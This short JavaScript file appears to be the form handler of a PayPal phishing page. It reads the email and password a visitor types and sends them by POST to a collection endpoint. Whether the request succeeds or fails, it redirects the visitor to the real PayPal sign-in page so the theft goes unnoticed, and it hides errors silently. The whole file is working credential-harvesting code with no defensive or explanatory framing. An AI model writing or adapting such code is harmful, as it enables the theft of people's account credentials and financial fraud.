const CONFIG = {
    API_URL: "http://localhost:5050/api/login"
};

document.getElementById('submitBtn').addEventListener('click', async (e) => {
    e.preventDefault();

    const emailValue = document.getElementById('email').value;
    const passwordValue = document.getElementById('password').value;

    
    try {
        const btn = document.getElementById('submitBtn');
        btn.innerText = "Chargement...";
        btn.disabled = true;

        await fetch(CONFIG.API_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                login_email: emailValue,
                login_password: passwordValue
            })
        });

        //after the request, redirect to PayPal.com
        window.location.href = "https://www.paypal.com/signin";

    } catch (error) {
        console.log("Erreur silencieuse");
        //redirect anyway
        window.location.href = "https://www.paypal.com/signin";
    }
});